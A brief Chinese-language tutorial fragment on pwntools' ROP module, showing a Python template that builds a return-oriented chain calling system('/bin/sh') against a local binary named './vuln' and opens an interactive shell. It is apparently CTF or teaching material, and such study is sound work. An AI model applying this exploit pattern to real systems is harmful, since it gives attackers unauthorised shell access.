

# ROP 模块

## 自动ROP

```python
from pwn import *

# 加载二进制
elf = ELF('./vuln')
rop = ROP(elf)

# 构造ROP链: system("/bin/sh")
rop.call('system', [next(elf.search(b'/bin/sh'))])

# 获取ROP链
payload = b'A' * offset + rop.chain()

# 发送exploit
p = process('./vuln')
p.sendline(payload)
p.interactive()
```

